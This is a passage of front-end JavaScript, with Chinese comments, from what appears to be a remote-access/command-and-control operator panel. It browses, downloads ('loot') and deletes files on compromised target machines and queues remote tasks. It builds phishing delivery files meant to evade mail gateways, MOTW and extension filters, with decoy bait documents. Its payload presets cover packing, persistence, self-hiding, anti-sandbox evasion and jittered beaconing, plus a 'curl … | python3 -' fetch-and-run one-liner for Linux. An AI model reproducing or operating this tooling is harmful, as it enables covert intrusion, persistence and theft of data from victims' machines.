  return base.replace(/[\\/]+$/, "") + sep + name;
}
function parentPath(p) {
  if (!p) return "";
  const norm = p.replace(/[\\/]+$/, "");
  const i = Math.max(norm.lastIndexOf("\\"), norm.lastIndexOf("/"));
  if (i <= 0) return norm;
  let up = norm.slice(0, i);
  if (/^[A-Za-z]:$/.test(up)) up += "\\";
  return up;
}

function renderFiles(entries) {
  if (!entries.length) {
    $("fs-body").innerHTML = '<div class="empty">空目录</div>';
    return;
  }
  const rows = entries.map((e, i) => {
    const icon = e.dir ? "📁" : "📄";
    return '<tr data-i="' + i + '">' +
      '<td style="width:22px">' + icon + "</td>" +
      '<td><span class="fname' + (e.dir ? " dir" : "") + '" data-i="' + i + '">' +
        esc(e.name) + "</span></td>" +
      '<td class="dim" style="width:86px;text-align:right">' +
        (e.dir ? "&lt;DIR&gt;" : fmtSize(e.size)) + "</td>" +
      '<td class="dim" style="width:130px">' + esc(e.mtime) + "</td>" +
      '<td style="width:150px;text-align:right">' +
        (e.dir ? "" :
          '<button class="sm" data-dl="' + i + '">下载</button> ') +
        '<button class="sm danger" data-rm="' + i + '">删除</button>' +
      "</td></tr>";
  }).join("");
  // table-layout:fixed 下宽度只认表头，必须写在 th 上，否则名称列被均分截断
  $("fs-body").innerHTML =
    '<table><thead><tr><th style="width:26px"></th>' +
    '<th style="width:auto">名称</th>' +
    '<th style="width:86px;text-align:right">大小</th>' +
    '<th style="width:132px">修改时间</th>' +
    '<th style="width:132px"></th></tr></thead><tbody>' + rows + "</tbody></table>";

  $("fs-body").querySelectorAll(".fname").forEach(el => {
    el.onclick = () => {
      const e = entries[Number(el.dataset.i)];
      if (e.dir) loadFiles(joinPath(S.fsPath, e.name));
    };
  });
  $("fs-body").querySelectorAll("[data-dl]").forEach(el => {
    el.onclick = () => pullFile(entries[Number(el.dataset.dl)]);
  });
  $("fs-body").querySelectorAll("[data-rm]").forEach(el => {
    el.onclick = () => removeFile(entries[Number(el.dataset.rm)]);
  });
}

async function pullFile(e) {
  const full = joinPath(S.fsPath, e.name);
  $("fs-info").textContent = "下载中: " + e.name + " …";
  try {
    const j = await api("/api/pull", {method: "POST",
      body: {session: S.cur, path: full}});
    // 拉回后留在回收区，不弹浏览器下载框：一次拉十个文件会弹十个窗
    $("fs-info").innerHTML = "已存入回收区: " + esc(j.name) +
      ' <a href="#" id="fs-goto-loot" style="color:var(--acc)">去看看</a>';
    const a = $("fs-goto-loot");
    if (a) a.onclick = (ev) => { ev.preventDefault(); setFsMode("local"); };
  } catch (err) {
    $("fs-info").textContent = "下载失败: " + err.message;
  }
}

async function removeFile(e) {
  const full = joinPath(S.fsPath, e.name);
  if (!confirm("确认删除目标机上的\n" + full + "\n？")) return;
  try {
    const j = await api("/api/task", {method: "POST",
      body: {session: S.cur, cmd: "rm", args: {path: full}}});
    await waitTask(j.task_id);
    loadFiles(S.fsPath);
  } catch (err) {
    $("fs-info").textContent = "删除失败: " + err.message;
  }
}

function waitTask(tid, timeoutMs) {
  const end = Date.now() + (timeoutMs || 120000);
  return new Promise((resolve, reject) => {
    const tick = async () => {
      try {
        const t = await api("/api/task/" + tid);
        if (t.status === 2 || t.status === 3) return resolve(t);
        if (Date.now() > end) return reject(new Error("任务超时"));
        setTimeout(tick, 600);
      } catch (e) { reject(e); }
    };
    tick();
  });
}

async function uploadFiles(files) {
  if (!S.cur) { $("fs-info").textContent = "先选择会话"; return; }
  for (const f of files) {
    if (f.size > 8 * 1024 * 1024) {
      $("fs-info").textContent = f.name + " 超过 8MB 上限，跳过";
      continue;
    }
    $("fs-info").textContent = "上传中: " + f.name + " (" + fmtSize(f.size) + ") …";
    try {
      const b64 = await new Promise((res, rej) => {
        const r = new FileReader();
        r.onload = () => res(String(r.result).split(",")[1] || "");
        r.onerror = () => rej(new Error("读取本地文件失败"));
        r.readAsDataURL(f);
      });
      const j = await api("/api/task", {method: "POST",
        body: {session: S.cur, cmd: "upload",
               args: {path: joinPath(S.fsPath, f.name), data_b64: b64}}});
      const t = await waitTask(j.task_id, 300000);
      if (t.status !== 2) throw new Error((t.output || "上传失败").slice(0, 200));
    } catch (e) {
      $("fs-info").textContent = "上传失败: " + e.message;
      return;
    }
  }
  $("fs-info").textContent = "上传完成";
  loadFiles(S.fsPath);
}

/* ------------------------------------------------------------ 投递 --
 * 只问两件事：① 用哪个载荷（现场编 / 用已有文件）② 用什么形态打开。
 * 已有文件按轨道分组、标体积，测试残留默认隐藏。
 */
/* 投递形态分组。与服务端 delivery.GROUPS 一一对应；前端内置一份是为了
 * 首屏就能渲染，不必等一次网络往返。
 * 顺序即推荐顺序：容器型最稳，解释器型最快，外壳型做补充。 */
const DV_GROUPS = [
  ["容器型 · 一个文件自带载荷", [
    ["iso",  "光盘镜像 .iso", "最稳 · Win10/11 双击挂载，绕过邮件网关与 MOTW"],
    ["img",  "磁盘镜像 .img", "同 iso · 网关只拦 .iso 时换这个"],
    ["zip",  "压缩包 .zip",   "最通用 · 解压后点根目录 lnk，不依赖 Win10"],
  ]],
  ["解释器型 · 系统自带宿主", [
    ["hta", "网页应用 .hta",   "最快 · mshta 直接跑，体积小"],
    ["vbs", "脚本 .vbs",       "过邮件过滤 · wscript 执行"],
    ["js",  "脚本 .js",        "同上 · JScript 引擎"],
    ["vbe", "脚本 .vbe",       "同 vbs · 绕过只查 .vbs 的规则"],
    ["jse", "脚本 .jse",       "同 js · 绕过只查 .js 的规则"],
    ["wsf", "脚本 .wsf",       "XML 分节 · 可载更大载荷"],
    ["bat", "批处理 .bat",     "cmd 执行 · certutil 解码，无需脚本宿主"],
    ["ps1", "PowerShell .ps1", "FromBase64String 落盘 · 需策略放行"],
    ["htm", "网页 .htm",       "IE / 内嵌浏览器打开触发 · 老环境兜底"],
  ]],
  ["直接可执行 / 外壳型", [
    ["scr",  "屏保 .scr",      "exe 改扩展名 · 双击必然执行"],
    ["lnk",  "快捷方式 .lnk",  "体积最小 · 不触发 MOTW · 需同目录载荷"],
    ["docm", "Word .docm",     "DDE 字段 · 打开提示更新链接"],
    ["pdf",  "PDF .pdf",       "OpenAction JavaScript"],
    ["url",  "网址 .url",      "Internet 快捷方式 · 指向 UNC"],
    ["scf",  "外壳 .scf",      "Explorer 直接执行"],
    ["reg",  "注册表 .reg",    "导入即写启动项 · 落地用"],
  ]],
];

function renderKinds() {
  const box = $("dv-kinds");
  let html = "";
  DV_GROUPS.forEach(function (g, gi) {
    html += '<div class="khead">' + esc(g[0]) + "</div>";
    html += '<div class="presets kgrid">';
    g[1].forEach(function (it) {
      html += '<button data-kind="' + esc(it[0]) + '">' +
              "<b>" + esc(it[1]) + "</b><span>" + esc(it[2]) + "</span></button>";
    });
    html += "</div>";
  });
  box.innerHTML = html;
  box.querySelectorAll("button").forEach(function (b) {
    b.onclick = () => setDeliverKind(b.dataset.kind);
  });
}

async function loadPayloads() {
  try {
    const j = await api("/api/payloads");
    S.payloads = j.payloads || [];
    renderPayloadOptions();
  } catch (e) {}
}

function renderPayloadOptions() {
  const sel = $("dv-exe");
  const showJunk = $("dv-show-junk").checked;
  const list = S.payloads.filter(p => showJunk || !p.junk);
  if (!list.length) {
    sel.innerHTML = '<option value="">（payloads 目录里没有可用文件）</option>';
    $("dv-pick-hint").textContent =
      "没有可用的历史载荷。勾上「显示测试残留」，或改用①的「上传本机文件」。";
    return;
  }
  const groups = [
    ["cs",  "C# 原生 · 轻量，双击就跑"],
    ["linux", "Linux 轨 · 单 .py，需 python3"],
    ["apk", "安卓"],
  ];
  let html = "";
  const up = list.filter(p => p.uploaded);
  if (up.length) {
    html += '<optgroup label="★ 我上传的">';
    up.forEach(function (p) {
      html += '<option value="' + esc(p.name) + '">' + esc(p.name) +
              " — " + esc(p.label) + "</option>";
    });
    html += "</optgroup>";
  }
  groups.forEach(function (g) {
    const rows = list.filter(p => p.lang === g[0] && !p.uploaded);
    if (!rows.length) return;
    html += '<optgroup label="' + esc(g[1]) + '">';
    rows.forEach(function (p) {
      html += '<option value="' + esc(p.name) + '">' + esc(p.name) +
              " — " + esc(p.label) + "</option>";
    });
    html += "</optgroup>";
  });
  const others = list.filter(p => !["cs", "linux", "apk"].includes(p.lang) && !p.uploaded);
  if (others.length) {
    html += '<optgroup label="其他">';
    others.forEach(function (p) {
      html += '<option value="' + esc(p.name) + '">' + esc(p.name) +
              " — " + esc(p.label) + "</option>";
    });
    html += "</optgroup>";
  }
  sel.innerHTML = html;
  const usable = S.payloads.filter(p => !p.junk).length;
  $("dv-pick-sum").textContent = usable + " 个可用 / 共 " + S.payloads.length + " 个文件";
  updatePickHint();
}

function updatePickHint() {
  const name = $("dv-exe").value;
  const p = S.payloads.find(x => x.name === name);
  const hint = $("dv-pick-hint");
  if (!p) { hint.textContent = ""; return; }
  const big = p.size > 3 * 1024 * 1024;
  hint.textContent = (big
    ? "⚠ 这个载荷 " + fmtSize(p.size) + "，包进 iso/hta 会让文件同样大，且 .py 轨在 iso 里容易被解压扫描抓到。"
    : "✓ " + p.label + "，适合直接包进投递文件。") +
    (p.stale ? "（旧版本，缺 19 个内置能力，建议改用①的「现场编一个 C#」）" : "");
}

function setDeliverSrc(src) {
  S.dvSrc = src;
  document.querySelectorAll("#dv-src button").forEach(function (b) {
    b.classList.toggle("on", b.dataset.src === src);
  });
  $("dv-g-build").style.display  = src === "build"  ? "block" : "none";
  $("dv-g-pick").style.display   = src === "pick"   ? "block" : "none";
  $("dv-g-upload").style.display = src === "upload" ? "block" : "none";
  if (src === "pick") { renderPayloadOptions(); updatePickHint(); }
}

function setDeliverKind(kind) {
  S.dvKind = kind;
  document.querySelectorAll("#dv-kinds button").forEach(function (b) {
    b.classList.toggle("on", b.dataset.kind === kind);
  });
  syncDeliverFields();
}

function syncDeliverFields() {
  const k = S.dvKind;
  const cont = (k === "iso" || k === "img" || k === "zip");
  $("dv-g-iso").style.display  = cont ? "flex" : "none";
  $("dv-g-bait").style.display = cont ? "block" : "none";
  $("dv-g-hta").style.display  = (k === "hta" || k === "htm") ? "block" : "none";
  $("dv-g-url").style.display  = (k === "url" || k === "reg") ? "block" : "none";
  $("dv-g-docm").style.display = (k === "docm") ? "block" : "none";
  if (cont) loadBait();
}

/* 读一个本机 File 成 base64（去掉 data: 前缀），走 /api/upload 传上去。 */
function fileToB64(file) {
  return new Promise(function (res, rej) {
    const fr = new FileReader();
    fr.onload = function () {
      const s = String(fr.result || "");
      res(s.slice(s.indexOf(",") + 1));
    };
    fr.onerror = () => rej(new Error("读取本机文件失败"));
    fr.readAsDataURL(file);
  });
}

async function uploadFile(file, role) {
  const b64 = await fileToB64(file);
  return await api("/api/upload", {
    method: "POST",
    body: {name: file.name, data: b64, role: role || "payload"},
  });
}

async function doUploadPayload() {
  const f = $("dv-file").files[0];
  const hint = $("dv-up-hint");
  if (!f) { hint.textContent = "先选一个本机文件。"; return; }
  hint.textContent = "上传中… " + f.name + "（" + fmtSize(f.size) + "）";
  try {
    const j = await uploadFile(f, "payload");
    hint.innerHTML = '<span class="ok">✓ 已上传 ' + esc(j.name) +
                     "  " + fmtSize(j.size) + "</span>，可以直接生成了。";
    await loadPayloads();
    const sel = $("dv-exe");
    sel.value = j.name;
    updatePickHint();
  } catch (e) {
    hint.innerHTML = '<span class="bad">上传失败: ' + esc(e.message) + "</span>";
  }
}

async function loadBait() {
  const sel = $("dv-bait");
  try {
    const j = await api("/api/bait");
    const list = j.files || [];
    let html = '<option value="">（不用诱饵真文件）</option>';
    list.forEach(function (f) {
      html += '<option value="' + esc(f.name) + '">' + esc(f.name) +
              " — " + fmtSize(f.size) + "</option>";
    });
    sel.innerHTML = html;
  } catch (e) {
    sel.innerHTML = '<option value="">（不用诱饵真文件）</option>';
  }
}

async function doUploadBait() {
  const f = $("dv-bait-file").files[0];
  if (!f) return;
  const sel = $("dv-bait");
  sel.innerHTML = '<option value="">上传中…</option>';
  try {
    const j = await uploadFile(f, "bait");
    await loadBait();
    sel.value = j.name;
  } catch (e) {
    toast("诱饵上传失败：" + e.message, true);
    await loadBait();
  }
}

async function doDeliver() {
  const out = $("dv-out");
  out.className = "res";
  const src = S.dvSrc;
  out.textContent = src === "build" ? "编译载荷并打包中（3~8 秒）…" : "打包中…";
  const body = {
    kind: S.dvKind,
    exe: src === "build" ? "" : ($("dv-exe").value || ""),
    display: $("dv-display").value.trim() || null,
    host: $("dv-host").value.trim(),
    port: parseInt($("dv-port").value || "18443"),
    transport: $("dv-tr").value,
    mode: $("dv-mode").value,
    vol: $("dv-vol").value,
    decoy: $("dv-decoy").value,
    title: $("dv-title").value,
    unc: $("dv-unc").value.trim(),
    cmd: $("dv-cmd").value.trim(),
    bait: $("dv-bait").value || "",
  };
  if (src !== "build" && !body.exe) {
    out.className = "res err";
    out.textContent = src === "upload"
      ? "先在①里选本机文件并点「上传到服务器」。"
      : "请先在①里选一个已有文件，或切回「现场编一个 C#」。";
    return;
  }
  try {
    const j = await api("/api/deliver", {method: "POST", body: body});
    out.className = "res";
    let extra = "";
    if (j.companions && j.companions.length) {
      extra = "<br>⚠ 还需要同目录的: " +
        j.companions.map(c => esc(c.name)).join("、");
    }
    out.innerHTML = '<div class="okline">✓ 生成完成</div>' +
      esc(j.artifact_name) + "  " + fmtSize(j.size) +
      "<br>怎么触发: " + esc(j.trigger || "-") + extra +
      '<br><button class="sm primary" id="dv-dl">下载到本机</button>';
    $("dv-dl").onclick = () => dl("/api/payloads/" + encodeURIComponent(j.artifact_name))
      .catch(e => toast("下载失败：" + e.message, true));
    loadPayloads();
  } catch (e) {
    out.className = "res err";
    out.textContent = "失败: " + e.message;
  }
}

/* ------------------------------------------------------------ 文件页 --
 * 两种模式共用同一张表格：
 *   S.fsMode = "remote"  目标机（/api/ls + pull/rm/upload）
 *   S.fsMode = "local"   本机回收区（/api/loot）
 * 两者操作语义相同（浏览 / 下载 / 删除），不拆页签。
 */
async function loadFiles(path) {
  if (S.fsMode === "local") return loadLoot();
  if (!S.cur) {
    $("fs-body").innerHTML = '<div class="empty">先选择左侧会话</div>';
    return;
  }
  $("fs-info").textContent = "读取中…";
  try {
    const j = await api("/api/ls", {method: "POST",
      body: {session: S.cur, path: path || ""}});
    S.fsPath = j.path || "";
    S.fsHome = S.fsHome || S.fsPath;
    $("fs-path").value = S.fsPath;
    $("fs-info").textContent = (j.entries || []).length + " 项 · " + S.fsPath;
    renderFiles(j.entries || []);
  } catch (e) {
    $("fs-info").textContent = "读取失败: " + e.message;
    $("fs-body").innerHTML = '<div class="empty bad">' + esc(e.message) + "</div>";
  }
}

function setFsMode(mode) {
  S.fsMode = mode;
  const local = mode === "local";
  $("fs-mode").textContent = local ? "💾 本机回收区" : "📡 目标机";
  $("fs-tb-remote").style.display = local ? "none" : "flex";
  $("fs-tb-local").style.display = local ? "flex" : "none";
  $("fs-up").style.display = local ? "none" : "";
  $("fs-home").style.display = local ? "none" : "";
  $("fs-go").style.display = local ? "none" : "";
  $("fs-path").style.display = local ? "none" : "";
  $("fs-label").style.display = local ? "" : "none";
  $("fs-path").value = local ? "" : S.fsPath;
  loadFiles(local ? "" : S.fsPath);
}

async function loadLoot() {
  const box = $("fs-body");
  try {
    const j = await api("/api/loot");
    const items = j.loot || [];
    $("fs-label").textContent = "本机回收区 · " + items.length + " 项 · ~/yitian/loot";
    if (!items.length) {
      box.innerHTML = '<div class="empty">还没有拉回任何文件<br>' +
        '<span class="hint">在目标机模式里点文件右侧的「下载」，或点「打包下载目录」</span></div>';
      return;
    }
    box.innerHTML = '<table><thead><tr><th style="width:auto">名称</th>' +
      '<th style="width:82px;text-align:right">大小</th>' +
      '<th style="width:132px">时间</th>' +
      '<th style="width:128px"></th></tr></thead><tbody>' +
      items.map(it =>
        "<tr><td>" + (it.dir ? "📁 " : "📄 ") + esc(it.name) + "</td>" +
        '<td class="dim" style="text-align:right">' + fmtSize(it.size) + "</td>" +
        '<td class="dim">' + fmtTime(it.mtime) + "</td>" +
        '<td style="text-align:right">' +
          '<button class="sm" data-ld="' + esc(it.name) + '">下载</button> ' +
          '<button class="sm danger" data-lr="' + esc(it.name) + '">删除</button>' +
        "</td></tr>").join("") +
      "</tbody></table>";
    box.querySelectorAll("[data-ld]").forEach(el => {
      // dl 是 async，不 await 也能跑，但失败提示必须有人接住，否则静默 reject
      el.onclick = () => dl("/api/loot/" + encodeURIComponent(el.dataset.ld))
        .catch(e => toast("下载失败：" + e.message, true));
    });
    box.querySelectorAll("[data-lr]").forEach(el => {
      el.onclick = async () => {
        if (!confirm("确认删除 " + el.dataset.lr + "？")) return;
        try {
          await api("/api/loot/" + encodeURIComponent(el.dataset.lr),
                    {method: "DELETE"});
          loadLoot();
        } catch (e) { alert(e.message); }
      };
    });
  } catch (e) {
    box.innerHTML = '<div class="empty bad">' + esc(e.message) + "</div>";
  }
}

/* ------------------------------------------------------------ 任务 -- */
const STATUS_TXT = {0: "待下发", 1: "已发送", 2: "完成", 3: "失败"};

async function loadTasks() {
  const box = $("tk-body");
  const all = $("tk-all").checked;
  try {
    const q = all ? "" : (S.cur ? "?session=" + encodeURIComponent(S.cur) : "");
    const j = await api("/api/tasks" + q);
    const list = j.tasks || [];
    $("tk-info").textContent = list.length + " 条";
    if (!list.length) { box.innerHTML = '<div class="empty">暂无任务</div>'; return; }
    box.innerHTML = '<table><thead><tr><th style="width:56px" title="任务序号：服务端自增主键，仅用于区分与轮询，与截屏内容无关">序号</th>' +
      '<th style="width:auto">命令</th>' +
      '<th style="width:92px">会话</th>' +
      "<th style='width:70px'>状态</th>" +
      // 152px：19 字符时间戳 + 左右各 10px padding 约需 150px，给 130px 会被裁掉分秒
      "<th style='width:152px'>时间</th></tr></thead><tbody>" +
      list.map(t => {
        const st = Number(t.status) || 0;
        const cls = st === 2 ? "ok" : (st === 3 ? "bad" : "warn");
        return '<tr data-tid="' + t.id + '">' +
          '<td class="dim">' + t.id + "</td>" +
          "<td>" + esc(t.cmd) + "</td>" +
          '<td class="dim">' + esc((t.session_id || "").slice(0, 8)) + "</td>" +
          '<td class="' + cls + '">' + (STATUS_TXT[st] || st) + "</td>" +
          '<td class="dim">' + fmtTime(t.created) + "</td></tr>";
      }).join("") +
      "</tbody></table>";
    box.querySelectorAll("tr[data-tid]").forEach(el => {
      el.onclick = () => {
        box.querySelectorAll("tr").forEach(r => r.classList.remove("sel"));
        el.classList.add("sel");
        showTask(Number(el.dataset.tid));
      };
    });
  } catch (e) {
    box.innerHTML = '<div class="empty bad">' + esc(e.message) + "</div>";
  }
}

async function showTask(tid) {
  const out = $("tk-out");
  // 首次点任务时把输出区展开（见 #p-tasks.no-sel 的注释）
  const pane = $("p-tasks");
  if (pane) pane.classList.remove("no-sel");
  out.textContent = "读取 #" + tid + " …";
  try {
    const t = await api("/api/task/" + tid);
    let txt = t.output || "";
    if (t.output_b64) txt = "[二进制输出 " + txt.length + " 字符 base64]";
    out.textContent = "#" + tid + "  " + t.cmd + "  status=" + t.status +
      "\nargs: " + JSON.stringify(t.args || {}) + "\n\n" + (txt || "（无输出）");
  } catch (e) {
    out.textContent = "失败: " + e.message;
  }
}

/* ------------------------------------------------------------ 构建 --
 * 默认路径零配置。三个场景预设固定住常用组合，高级选项收进 <details>。
 */
const PRESETS = {
  // 两个 C# 预设的加壳/隐藏/持久化/对抗配置完全相同，差异只有连接模式
  // （session 长连接 vs beacon 轮询）与 sleep 间隔。
  quick:   {lang: "cs",  pack: true,  autopersist: true,  autohide: true,
            evasion: true, evasionStrict: false,
            mode: "session", tr: "tcp", sleep: 5,  jitter: 20,
            hint: "C# 原生 exe + 加密壳。长连接常驻，命令秒级回显，" +
                  "适合自己盯着操作。隐藏/持久化/对抗链同样是上线即自动执行。"},
  // 免杀优先：beacon + http，无常驻 socket，网络侧只见周期性 HTTPS 轮询；
  // sleep=90 + jitter=40 使间隔落在 54~126 秒随机，打散周期性 beaconing 特征；
  // evasionStrict 开严格对抗链，启动略慢、体积略增。代价是每条命令最多等一个周期。
  stealth: {lang: "cs",  pack: true,  autopersist: true,  autohide: true,
            evasion: true, evasionStrict: true,
            mode: "beacon", tr: "http", sleep: 90, jitter: 40,
            hint: "C# + 加密壳。90 秒轮询（±40% 抖动）走 HTTP，无常驻连接、" +
                  "外连无固定周期，抗流量分析最强。代价：命令最多等 90 秒才回。"},
  // Linux 轨：单 .py，目标机只需 python3。产物是脚本，一行命令走 curl | python3 -。
  linux:   {lang: "linux", pack: false, autopersist: true, autohide: true,
            evasion: false, evasionStrict: false,
            mode: "session", tr: "tcp", sleep: 5,  jitter: 20,
            hint: "Linux 单文件 .py，需 python3。生成后直接给出 " +
                  "curl -fsSL <链接> | python3 - 一行命令；落地即自隐藏到 " +
                  "~/.cache/fontconfig/ 并按 cron→systemd→shellrc 择优自启。"},
  mobile:  {lang: "apk", pack: false, autopersist: false, autohide: false,
            evasion: false, evasionStrict: false,
            mode: "session", tr: "tcp", sleep: 5,  jitter: 20,
            hint: "Android APK，需 Android 5.0+，装完要手动给权限。"},
};

function applyPreset(key) {
  S.preset = key;
  const p = PRESETS[key];
  document.querySelectorAll("#presets button").forEach(b => {
    b.classList.toggle("on", b.dataset.preset === key);
  });
  $("b-lang").value = p.lang;
  $("b-pack").checked = p.pack;
  $("b-autopersist").checked = p.autopersist;
  $("b-autohide").checked = p.autohide;
  $("b-evasion").checked = !!p.evasion;
  $("b-evasion-strict").checked = !!p.evasionStrict;
  $("b-mode").value = p.mode;
  $("b-tr").value = p.tr;
  $("b-sleep").value = p.sleep;
  $("b-jitter").value = p.jitter;
  syncLangFields();
  updateNameHint();
  // JS 赋值改控件不触发 change，摘要必须在这里显式重算
  renderSummary();
}

/* 语言相关字段的显隐：预设切换和手动切换都要走这里 */
function syncLangFields() {
  const v = $("b-lang").value;
  const tr = $("b-tr").value;
  // DNS 域只在 dns 传输下有意义；C# 轨不支持 dns，下面会把它改回 tcp
  $("b-dnsbox").style.display = (tr === "dns") ? "block" : "none";
  $("b-apk").style.display = (v === "apk") ? "block" : "none";
  // 驻留/加壳/对抗对 C# 与 Linux 都适用，只有 APK 不适用
  $("b-resident").style.display = (v === "apk") ? "none" : "block";
  // C# 轨不支持 DNS 传输，选到 dns 时给个明确提示而不是等构建失败
  if (v === "cs" && tr === "dns") {
    $("b-tr").value = "tcp";
    $("b-dnsbox").style.display = "none";
  }
}

/* 文件名提示：显示最终落地的完整文件名 */
function updateNameHint() {
  const lang = $("b-lang").value;
  const n = ($("b-name").value || "yj_01").trim();
  // Linux 轨产出 .py，其余 .exe / .apk
  const ext = lang === "apk" ? ".apk" : (lang === "linux" ? ".py" : ".exe");
  $("name-hint").textContent = "产出: " + n + ext;
  renderSummary();
}

/* 配置摘要。构建参数散在 6 个下拉框、4 个输入框、5 个复选框里，
   点生成前逐个回头核对不现实。这里摊开最终生效值。
   回连地址与端口用黄铜色：填错这两项载荷永远不上线。 */
function renderSummary() {
  const el = $("b-sum");
  if (!el) return;
  const lang = $("b-lang").value;
  const mode = $("b-mode").value;
  const tr = $("b-tr").value;
  const host = $("b-host").value;
  const port = $("b-port").value;
  const pack = $("b-pack").checked;
  const ap = $("b-autopersist").checked;
  const ah = $("b-autohide").checked;
  const ev = $("b-evasion").checked;
  const langName = {cs: "C# exe", linux: "Linux .py", sh: "Linux .py",
                    elf: "Linux .py", apk: "Android APK"}[lang] || lang;
  const rows = [
    ["回连", "<i>" + esc(host) + ":" + esc(port) + "</i> · " + esc(tr)],
    ["形态", esc(langName) + (pack ? " · 加壳" : " · 裸")],
    ["模式", esc(mode) + (mode === "beacon"
        ? " · " + esc($("b-sleep").value) + "s ±" + esc($("b-jitter").value) + "%"
        : " · 长连接")],
    ["驻留", lang === "apk" ? "不适用"
        : (ap ? "开 · " + esc($("b-pm").value) : "<em>关</em>")
          + (ah ? " · 自隐藏" : "")],
    ["对抗", lang === "apk" ? "不适用"
        : (ev ? "反沙箱门禁" + ($("b-evasion-strict").checked ? " · 长休眠" : "")
              : "<em>关</em>")],
  ];
  el.innerHTML = rows.map(r =>
    '<span class="sk">' + r[0] + '</span><span class="sv">' + r[1] + "</span>"
  ).join("");
}

/* 回连地址候选：从 /api/env 拉本机所有 IPv4，连同服务端默认域名一起
 * 喂给自绘下拉，并同步服务端真实端口。
 *
 * 这里只准备「候选」，绝不覆盖输入框里的值。上一版是无条件
 * sel.value = lan，把默认域名和操作员手填的内容全冲掉了——
 * 而且它是个 <select>，物理上就填不进域名。
 */
function hostOptions() {
  const j = S.env || {};
  const out = [];
  const seen = {};
  const push = (v, note) => {
    if (!v || seen[v]) return;
    seen[v] = 1;
    out.push({ v: v, note: note || "" });
  };
  if (j.default_host) push(j.default_host, "默认");
  (j.ips || []).forEach(ip => push(
    ip, ip.startsWith("127.") ? "本机测试" : "本机网卡"));
  return out;
}

/* 自绘下拉。input 里照样随便打字，点右侧箭头才开面板。
 * 面板位置、配色、行高都跟 select 一套，不再弹系统白底列表。
 *
 * 面板挂在 document.body 上，用 getBoundingClientRect() 算 fixed 坐标。
 * 塞在 .cbox 里面会被 .sbody 的 overflow-y:auto 裁掉——回连地址就在
 * 那个容器里，输入框靠下时候选列表直接被底边切一半。
 *
 * 全局监听器只装一次：所有组合框共用一个 active，谁开谁登记，
 * 关闭时清空。这样重复调用 bindCombo 也不会堆监听器。
 */
let _comboActive = null;

document.addEventListener("mousedown", ev => {
  const a = _comboActive;
  if (!a) return;
  // 点面板内部（选项自己处理）、点输入框、点箭头按钮，都不算"点外面"。
  // 点输入框也要收起——以前点它不关，面板一直挡着下面的内容。
  if (a.pop.contains(ev.target)) return;
  if (a.box.contains(ev.target)) { a.close(); return; }
  a.close();
}, true);

// 窗口尺寸变了或页面滚了，fixed 坐标就失效了，直接收起，别让面板飘在错位处
window.addEventListener("resize", () => { if (_comboActive) _comboActive.close(); });
window.addEventListener("scroll", () => { if (_comboActive) _comboActive.close(); }, true);

function bindCombo(boxId, inputId) {
  const box = $(boxId);
  const inp = $(inputId);
  if (!box || !inp) return;
  const btn = box.querySelector(".cbox-btn");
  if (!btn) return;
  // 已经绑过就别再绑一遍，否则 btn.onclick 被覆盖、input 监听器叠加
  if (box.dataset.comboBound) return;
  box.dataset.comboBound = "1";

  const close = () => {
    if (box._pop) {
      box._pop.remove();
      box._pop = null;
    }
    box.classList.remove("on");
    btn.setAttribute("aria-expanded", "false");
    if (_comboActive && _comboActive.box === box) _comboActive = null;
  };

  /* 面板定位：默认向下弹；下方空间不够就向上弹。
     宽度跟着输入框，左右夹在视口内，避免靠右的投递面板溢出。 */
  const place = (pop) => {
    const r = inp.getBoundingClientRect();
    const vw = window.innerWidth, vh = window.innerHeight;
    const w = r.width;
    let left = r.left;
    if (left + w > vw - 8) left = Math.max(8, vw - 8 - w);
    pop.style.width = w + "px";
    pop.style.left = left + "px";

    // 先贴到下方量高度，再决定要不要翻上去
    pop.style.top = (r.bottom + 4) + "px";
    pop.classList.remove("up");
    const ph = pop.offsetHeight;
    if (r.bottom + 4 + ph > vh - 8 && r.top - 4 - ph >= 8) {
      pop.style.top = (r.top - 4 - ph) + "px";
      pop.classList.add("up");
    }
  };

  const open = () => {
    close();
    const opts = hostOptions();
    const pop = document.createElement("div");
    pop.className = "cbox-pop";
    const cur = inp.value.trim();
    if (!opts.length) {
      pop.innerHTML = '<div class="cbox-opt" style="cursor:default">' +
        "没有候选，直接输入域名或 IP</div>";
    } else {
      pop.innerHTML = opts.map(o =>
        '<div class="cbox-opt' + (o.v === cur ? " on" : "") + '" data-v="' +
        esc(o.v) + '"><b>' + esc(o.v) + "</b>" +
        (o.note ? "<span>" + esc(o.note) + "</span>" : "") + "</div>"
      ).join("");
    }
    document.body.appendChild(pop);
    box._pop = pop;
    box.classList.add("on");
    btn.setAttribute("aria-expanded", "true");
    place(pop);
    _comboActive = { box: box, pop: pop, close: close };

    pop.querySelectorAll(".cbox-opt[data-v]").forEach(el => {
      el.onmousedown = ev => {
        ev.preventDefault();          // 别让输入框先失焦
        inp.value = el.dataset.v;
        close();
        // 走一遍 onchange/oninput，摘要才会跟着更新
        inp.dispatchEvent(new Event("input", { bubbles: true }));
        inp.dispatchEvent(new Event("change", { bubbles: true }));
        inp.focus();
      };
    });
  };

  btn.onclick = ev => {
    ev.stopPropagation();
    if (box._pop) close(); else open();
  };

  inp.addEventListener("keydown", ev => {
    if (ev.key === "Escape") { close(); return; }
    // 下箭头开面板，键盘也能用；已开时交给面板内的方向键
    if (ev.key === "ArrowDown" && !box._pop) {
      ev.preventDefault();
      open();
      const first = box._pop && box._pop.querySelector(".cbox-opt[data-v]");
      if (first) first.classList.add("hl");
    }
  });
  // 输入框内容变了就收起面板，避免候选和实际值对不上
  inp.addEventListener("input", () => close());
}

async function loadHosts() {
  const inp = $("b-host");
  const inp2 = $("dv-host");
  try {
    const j = await api("/api/env");
    S.env = j;                       // 候选从这里取，见 hostOptions()

    // 只在输入框为空时补默认值，已经有内容就不动
    if (inp && !inp.value.trim() && j.default_host) inp.value = j.default_host;
    if (inp2 && !inp2.value.trim() && j.default_host) inp2.value = j.default_host;

    // 端口必须与服务端实际监听一致。硬编码 8443 而服务器在 18443 时，
    // 载荷连的是空端口，握手被拒，服务端不会有任何连接日志。
    if (j.default_port) {
      $("b-port").value = j.default_port;
      const dp = $("dv-port");
      if (dp) dp.value = j.default_port;
    }
    // 三个传输各自的实际监听端口，供 doBuild() 做错配拦截
    S.envPorts = j.ports || null;
    // 载荷体积跟着 env 一起回来，这里刷一遍页面上所有占位
    refreshSizeLabels();

    const cur = (inp && inp.value.trim()) || "";
    $("host-hint").textContent = cur
      ? "当前回连 " + cur + "，端口 " + (j.default_port || "") +
        " 取自服务端实际监听值。载荷在本机跑就填 127.0.0.1。"
      : "只找到回环地址，目标机在别的机器上时需要手动填可达 IP 或域名。";
